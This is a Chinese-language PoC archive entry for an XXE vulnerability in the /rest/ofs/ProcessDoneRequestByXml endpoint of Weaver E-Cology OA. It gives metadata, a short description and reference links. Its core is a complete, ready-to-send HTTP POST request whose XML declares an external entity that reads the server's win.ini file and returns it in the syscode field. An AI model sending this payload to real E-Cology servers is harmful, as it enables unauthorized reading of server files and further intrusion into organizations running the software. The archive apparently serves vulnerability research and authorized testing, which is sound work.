---
title: 泛微OA E-Cology /rest/ofs/ProcessDoneRequestByXml XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 泛微
product: 泛微OA
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/iaaWC9J0gob_DEZVQ8CNsoLbZayloaB6eKYf6bQtPWzoDYOra1qvmFS5I1DsnP56B0oeRfn8L8cep5U6D5pMq4_YMoIQf3L75Av2c2ASSIt-4AniyaTNOmVijm8fqh7L2OdwvzZXiaNq4sI
references:
- https://zhuanlan.zhihu.com/p/643708947
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
- https://cn-sec.com/archives/1877844.html
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://cn-sec.com/archives/1876204.html
- https://cn-sec.com/archives/1874193.html
- https://it.shanghaitech.edu.cn/2023/0714/c8406a1079553/page.htm
- https://www.h3c.com/cn/d_202309/1931106_30003_0.htm
- https://qkl.seebug.org/vuldb/ssvid-99720
- https://stack.chaitin.com/techblog/detail/125
---

# 泛微OA E-Cology /rest/ofs/ProcessDoneRequestByXml XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iaaWC9J0gob_DEZVQ8CNsoLbZayloaB6eKYf6bQtPWzoDYOra1qvmFS5I1DsnP56B0oeRfn8L8cep5U6D5pMq4_YMoIQf3L75Av2c2ASSIt-4AniyaTNOmVijm8fqh7L2OdwvzZXiaNq4sI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：泛微OA
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

泛微e-cology是一款由泛微网络科技开发的协同管理平台，支持人力资源、财务、行政等多功能管理和移动办公。泛微e-cology系统接口&nbsp;/rest/ofs/ProcessDoneRequestByXml 存在XXE漏洞

## PoC

```http
POST /rest/ofs/ProcessDoneRequestByXml HTTP/1.1
Host: 
Content-Type: application/xml
Content-Length: 569
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36 skyeye-scanner
Cookie: JSESSIONID=1596D16691A3C7B7587E2064A18BC201; ASP.NET_SessionId=phs2t2yisvhzjfbfiqkaprxp; show_vpn=0
Accept-Encoding: gzip

<?xml version='1.0' encoding='UTF-8'?>
<!DOCTYPE foo [
<!ENTITY test SYSTEM "file:///c://Windows//win.ini">
]>
<OtherFlowData>
  <syscode>&test;</syscode>
  <flovid>2</flovid>
  <reauestname>标题名称TEST</reauestname>
  <sworkf1owname>流程类型测试用</sworkf1owname>
  <nodename>节点名称</nodename>
  <pcur1>/test.jsp</pcur1>
  <appurl></appurl>
  <viewtype>1</viewtype>
  <creator>ofs01</creator>
  <createdatetime>2018-01-20 01:43:43</createdatetime>
  <receiver>ofs02</receiver>
  <receivedatetime>2024-01-20 01:43:43</receivedatetime>
</OtherFlowData>
```

独立文件：[`pocs/2026/2026_泛微oa-e-cology-rest-ofs-processdonerequestbyxml-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_泛微oa-e-cology-rest-ofs-processdonerequestbyxml-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://zhuanlan.zhihu.com/p/643708947
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
- https://cn-sec.com/archives/1877844.html
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://cn-sec.com/archives/1876204.html
- https://cn-sec.com/archives/1874193.html
- https://it.shanghaitech.edu.cn/2023/0714/c8406a1079553/page.htm
- https://www.h3c.com/cn/d_202309/1931106_30003_0.htm
- https://qkl.seebug.org/vuldb/ssvid-99720
- https://stack.chaitin.com/techblog/detail/125
